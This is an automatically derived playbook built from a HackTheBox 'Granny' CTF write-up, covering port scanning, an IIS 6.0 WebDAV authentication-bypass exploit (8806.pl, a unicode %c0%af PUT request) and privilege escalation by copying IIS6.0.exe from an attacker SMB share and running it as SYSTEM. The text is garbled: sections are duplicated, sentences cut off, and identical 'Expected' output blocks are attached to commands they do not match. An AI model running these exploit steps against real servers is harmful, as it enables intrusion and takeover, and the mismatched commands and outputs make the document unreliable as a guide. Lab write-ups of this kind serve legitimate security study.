# Granny

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D00E9511E826478D`
> Repository: siunam321/CTF-Writeups
> Original path: HackTheBox/Granny/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Granny/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this HackTheBox Granny machine, you'll learn: Exploiting Microsoft IIS 6.0 WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow, privilege escalation via exploiting MS09-020 Kernel Exploit, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this HackTheBox Granny machine, you'll learn: Exploiting Microsoft IIS 6.0 WebDAV 'ScStoragePathFromUrl' Remote Buffer Overflow, privilege escalation via exploiting MS09-020 Kernel Exploit, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Granny and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- HTTP on TCP port 80
- Initial Foothold
- Initial Foothold (command 2)

## Tools

nmap, curl, netcat, python, file, radare2, impacket

## Phases

### enumeration: Service Enumeration

Create 2 environment variables for convenience: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, we have 1 port is opened:

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:01(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:03(HKT)]
└> export LHOST=`ifconfig tun0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:06(HKT)]
└> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt
[...]
Open {target_ip}:80
[...]
PORT   STATE SERVICE REASON  VERSION
80/tcp open  http    syn-ack Microsoft IIS httpd 6.0
| http-webdav-scan: 
|   Server Type: Microsoft-IIS/6.0
|   WebDAV type: Unknown
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, DELETE, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH, MKCOL, LOCK, UNLOCK
|   Public Options: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
|_  Server Date: Tue, 01 Aug 2023 07:02:42 GMT
|_http-server-header: Microsoft-IIS/6.0
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD DELETE COPY MOVE PROPFIND PROPPATCH SEARCH MKCOL LOCK UNLOCK PUT POST
|_  Potentially risky methods: TRACE DELETE COPY MOVE PROPFIND PROPPATCH SEARCH MKCOL LOCK UNLOCK PUT
|_http-title: Under Construction
Servic
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:02:08(HKT)]
└> sudo nmap -sU $RHOSTS -oN scanning/nmap-udp-top1000.txt
[...]
Not shown: 1000 open|filtered udp ports (no-response)

### analysis: HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: In here, we can see that the web application is using Microsoft IIS (Internet Information Services) version 6, and the index page (/) is currently under construction. Note: Microsoft IIS is an extensible web server created by Microsoft for use with the Windows NT family. (From https://en.wikipedia.org/wiki/Internet_Information_Services) Normally, you would see IIS version 10, so right off the bat, when I saw the ancient old IIS version 6 (Released on 2

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:03:04(HKT)]
└> echo "$RHOSTS granny.htb" | sudo tee -a /etc/hosts
{target_ip} granny.htb
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:04:43(HKT)]
└> searchsploit iis 6.0
-------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                    |  Path
-------------------------------------------------------------------------------------------------- ---------------------------------
Microsoft IIS 4.0/5.0/6.0 - Internal IP Address/Internal Network Name Disclosure                  | windows/remote/21057.txt
Microsoft IIS 5.0/6.0 FTP Server (Windows 2000) - Remote Stack Overflow                           | windows/remote/9541.pl
Microsoft IIS 5.0/6.0 FTP Server - Stack Exhaustion Denial of Service                             | windows/dos/9587.txt
Microsoft IIS 6.0 - '/AUX / '.aspx' Remote Denial of Service                                      | windows/dos/3965.pl
Microsoft IIS 6.0 - ASP Stack Overflow Sta

### exploitation: Initial Foothold

We can mirror 8806.pl and see what it does: After reading all the ~~poorly~~ written Perl code and research on CVE-2009-1122, CVE-2009-1535, Microsoft IIS 6.0 WebDAV has a vulnerability that fails to properly handle unicode tokens when parsing the URI and sending back data. Attackers can read, list, download, upload files into a password protected WebDAV folder. So, let's test the exploit: Try to upload a file to the webroot directory: It uploaded our testing file! And we can read that file! Let

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:25:52(HKT)]
└> searchsploit -m 8806
  Exploit: Microsoft IIS 6.0 - WebDAV Remote Authentication Bypass (2)
      URL: https://www.exploit-db.com/exploits/8806
     Path: /usr/share/exploitdb/exploits/windows/remote/8806.pl
    Codes: CVE-2009-1122, CVE-2009-1535
 Verified: True
File Type: Perl script text executable
Copied to: /home/siunam/ctf/htb/Machines/Granny/8806.pl
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:36(HKT)]
└> perl 8806.pl                             

  $ Microsoft IIS 6.0 WebDAV Remote Authentication Bypass Exploit
  $ written by ka0x 
  $ 25/05/2009

usage:
   perl $0  

example:
   perl $0 localhost dir/
   perl $0 localhost dir/file.txt
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:50(HKT)]
└> perl 8806.pl granny.htb foobar
write 'help' for get help list
$> help

		- OPTIONS -

	help		give this help list
	source		get file content
	path		get directory contents
	put		put file
	quit		exit exploit

$> put
[*] Insert a local file (ex: /root/file.txt): testing.txt
HTTP/1.1 201 Created
Connection: close
Date: Tue, 01 Aug 2023 07:36:55 GMT
Server: Microsoft-IIS/6.0
MicrosoftOfficeWebServer: 5.0_Pub
X-Powered-By: ASP.NET
Location: http://granny.htb/foobarmy_file.txt
Content-Length: 0
Allow: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH,
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|17:05:40(HKT)]
└> python3 WebDAV-Remote-Authentication-Bypass.py
b'PUT /%c0%af/dce6e78f-0b94-4fcc-b06e-07cc76a40b87.txt HTTP/1.1\r\nHost:

### exploitation: Initial Foothold (command 2)

We can mirror 8806.pl and see what it does: After reading all the ~~poorly~~ written Perl code and research on CVE-2009-1122, CVE-2009-1535, Microsoft IIS 6.0 WebDAV has a vulnerability that fails to properly handle unicode tokens when parsing the URI and sending back data. Attackers can read, list, download, upload files into a password protected WebDAV folder. So, let's test the exploit: Try to upload a file to the webroot directory: It uploaded our testing file! And we can read that file! Let

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:29:07(HKT)]
└> echo -n 'testing' > testing.txt
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:36(HKT)]
└> perl 8806.pl                             

  $ Microsoft IIS 6.0 WebDAV Remote Authentication Bypass Exploit
  $ written by ka0x 
  $ 25/05/2009

usage:
   perl $0  

example:
   perl $0 localhost dir/
   perl $0 localhost dir/file.txt
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:50(HKT)]
└> perl 8806.pl granny.htb foobar
write 'help' for get help list
$> help

		- OPTIONS -

	help		give this help list
	source		get file content
	path		get directory contents
	put		put file
	quit		exit exploit

$> put
[*] Insert a local file (ex: /root/file.txt): testing.txt
HTTP/1.1 201 Created
Connection: close
Date: Tue, 01 Aug 2023 07:36:55 GMT
Server: Microsoft-IIS/6.0
MicrosoftOfficeWebServer: 5.0_Pub
X-Powered-By: ASP.NET
Location: http://granny.htb/foobarmy_file.txt
Content-Length: 0
Allow: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH,
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|17:05:40(HKT)]
└> python3 WebDAV-Remote-Authentication-Bypass.py
b'PUT /%c0%af/dce6e78f-0b94-4fcc-b06e-07cc76a40b87.txt HTTP/1.1\r\nHost:

### exploitation: Initial Foothold (command 3)

We can mirror 8806.pl and see what it does: After reading all the ~~poorly~~ written Perl code and research on CVE-2009-1122, CVE-2009-1535, Microsoft IIS 6.0 WebDAV has a vulnerability that fails to properly handle unicode tokens when parsing the URI and sending back data. Attackers can read, list, download, upload files into a password protected WebDAV folder. So, let's test the exploit: Try to upload a file to the webroot directory: It uploaded our testing file! And we can read that file! Let

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:37:02(HKT)]
└> curl http://granny.htb/foobarmy_file.txt
testing
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:36(HKT)]
└> perl 8806.pl                             

  $ Microsoft IIS 6.0 WebDAV Remote Authentication Bypass Exploit
  $ written by ka0x 
  $ 25/05/2009

usage:
   perl $0  

example:
   perl $0 localhost dir/
   perl $0 localhost dir/file.txt
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|15:36:50(HKT)]
└> perl 8806.pl granny.htb foobar
write 'help' for get help list
$> help

		- OPTIONS -

	help		give this help list
	source		get file content
	path		get directory contents
	put		put file
	quit		exit exploit

$> put
[*] Insert a local file (ex: /root/file.txt): testing.txt
HTTP/1.1 201 Created
Connection: close
Date: Tue, 01 Aug 2023 07:36:55 GMT
Server: Microsoft-IIS/6.0
MicrosoftOfficeWebServer: 5.0_Pub
X-Powered-By: ASP.NET
Location: http://granny.htb/foobarmy_file.txt
Content-Length: 0
Allow: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, COPY, MOVE, PROPFIND, PROPPATCH, SEARCH,
...
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|17:05:40(HKT)]
└> python3 WebDAV-Remote-Authentication-Bypass.py
b'PUT /%c0%af/dce6e78f-0b94-4fcc-b06e-07cc76a40b87.txt HTTP/1.1\r\nHost:

### analysis: NT AUTHORITY\\NETWORK SERVICE to NT AUTHORITY\\SYSTEM

After gaining initial foothold, the first thing we can do is escalate our privilege to a higher level of privilege, like SYSTEM or Administrators user. To do so, we need to enumerate the system. Find local users: Non-default local user: Lakis User Lakis details: This user isn't a member of Administrator. Check current user's privilege: In here, we have SeImpersonatePrivilege. Maybe we can abuse SeImpersonatePrivilege to escalate our privilege to SYSTEM via potato exploits. Note: By default, all

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|19:20:41(HKT)]
└> mv /home/siunam/Downloads/MS09-020-KB970483-CVE-2009-1535-IIS6.zip .
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Granny)-[2023.08.01|19:20:43(HKT)]
└> unzip MS09-020-KB970483-CVE-2009-1535-IIS6.zip
Archive:  MS09-020-KB970483-CVE-2009-1535-IIS6.zip
   creating: MS09-020-KB970483-CVE-2009-1535-IIS6/
  inflating: MS09-020-KB970483-CVE-2009-1535-IIS6/IIS6.0.exe
```

**Expected:** c:\windows\system32\inetsrv>net user
[...]
-------------------------------------------------------------------------------
Administrator            ASPNET                   Guest                    
IUSR_GRANPA              IWAM_GRANPA              Lakis                    
SUPPORT_388945a0
...
c:\windows\system32\inetsrv>net user Lakis
User name                    Lakis
Full Name                    Papalakis
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
c:\windows\system32\inetsrv>whoami /priv
[...]
Privilege Name                Description                               State   
============================= ========================================= ========
SeAuditPrivilege              Generate security audits                  Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enab

### analysis: NT AUTHORITY\\NETWORK SERVICE to NT AUTHORITY\\SYSTEM (command 2)

After gaining initial foothold, the first thing we can do is escalate our privilege to a higher level of privilege, like SYSTEM or Administrators user. To do so, we need to enumerate the system. Find local users: Non-default local user: Lakis User Lakis details: This user isn't a member of Administrator. Check current user's privilege: In here, we have SeImpersonatePrivilege. Maybe we can abuse SeImpersonatePrivilege to escalate our privilege to SYSTEM via potato exploits. Note: By default, all

```bash
c:\windows\system32\inetsrv>copy \\{target_ip}\ATTACKER_SHARE\IIS6.0.exe C:\Windows\Temp\IIS6.0.exe
        1 file(s) copied.
```

**Expected:** c:\windows\system32\inetsrv>net user
[...]
-------------------------------------------------------------------------------
Administrator            ASPNET                   Guest                    
IUSR_GRANPA              IWAM_GRANPA              Lakis                    
SUPPORT_388945a0
...
c:\windows\system32\inetsrv>net user Lakis
User name                    Lakis
Full Name                    Papalakis
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
c:\windows\system32\inetsrv>whoami /priv
[...]
Privilege Name                Description                               State   
============================= ========================================= ========
SeAuditPrivilege              Generate security audits                  Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enab

### analysis: NT AUTHORITY\\NETWORK SERVICE to NT AUTHORITY\\SYSTEM (command 3)

After gaining initial foothold, the first thing we can do is escalate our privilege to a higher level of privilege, like SYSTEM or Administrators user. To do so, we need to enumerate the system. Find local users: Non-default local user: Lakis User Lakis details: This user isn't a member of Administrator. Check current user's privilege: In here, we have SeImpersonatePrivilege. Maybe we can abuse SeImpersonatePrivilege to escalate our privilege to SYSTEM via potato exploits. Note: By default, all

```bash
c:\windows\system32\inetsrv>C:\Windows\Temp\IIS6.0.exe whoami
nt authority\system
-------------------------------------------
kindle-->Got WMI process Pid: 1872
begin to try
kindle-->Found token SYSTEM
kindle-->Command:whoami
```

**Expected:** c:\windows\system32\inetsrv>net user
[...]
-------------------------------------------------------------------------------
Administrator            ASPNET                   Guest                    
IUSR_GRANPA              IWAM_GRANPA              Lakis                    
SUPPORT_388945a0
...
c:\windows\system32\inetsrv>net user Lakis
User name                    Lakis
Full Name                    Papalakis
[...]
Local Group Memberships      *Users                
Global Group memberships     *None
...
c:\windows\system32\inetsrv>whoami /priv
[...]
Privilege Name                Description                               State   
============================= ========================================= ========
SeAuditPrivilege              Generate security audits                  Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enab

### analysis: Rooted

root.txt:

**Expected:** C:\Documents and Settings\Administrator\Desktop>type root.txt
{Redacted}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HackTheBox/Granny/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HackTheBox/Granny/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
